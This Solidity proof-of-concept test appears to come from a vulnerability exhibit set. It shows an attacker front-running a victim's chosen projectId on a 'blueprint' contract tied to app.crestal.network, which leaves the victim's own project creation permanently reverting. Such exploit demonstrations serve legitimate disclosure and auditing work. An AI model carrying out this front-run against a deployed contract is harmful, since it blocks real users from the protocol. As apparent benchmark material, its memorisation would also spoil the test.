// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9115_L01_r2 is ExhibitHarness {
    bytes32 constant PV = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
    string constant PARAM = "cmVjUGFyYW0=";
    string constant URL = "https://app.crestal.network";

    function _aliceCreate(bytes32 pid) private returns (bool ok) {
        vm.prank(address(0xA11CE));
        (ok,) = address(blueprint).call(
            abi.encodeCall(blueprint.createProjectIDAndProposalRequest, (pid, PARAM, URL))
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xCAFE);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Probe before: a legitimate user creates a project with a fresh projectId
        bytes32 bobPid = keccak256("bob project");
        bytes memory d = abi.encodeCall(blueprint.createProjectIDAndProposalRequest, (bobPid, PARAM, URL));
        vm.prank(address(0xB0B));
        (bool okBefore,) = address(blueprint).call(d);
        _probe("freshProjectCreate", address(blueprint), d);
        assertTrue(okBefore, "probe before failed");

        // Attack: attacker front-runs Alice by registering her chosen projectId first
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(PV, "attacker param", URL);

        // Probe after: Alice's fresh create with her own projectId now reverts permanently
        bytes memory dA = abi.encodeCall(blueprint.createProjectIDAndProposalRequest, (PV, PARAM, URL));
        vm.prank(address(0xA11CE));
        (bool okAfter,) = address(blueprint).call(dA);
        _probe("freshProjectCreate", address(blueprint), dA);
        assertFalse(okAfter, "victim create unexpectedly succeeded");
    }
}
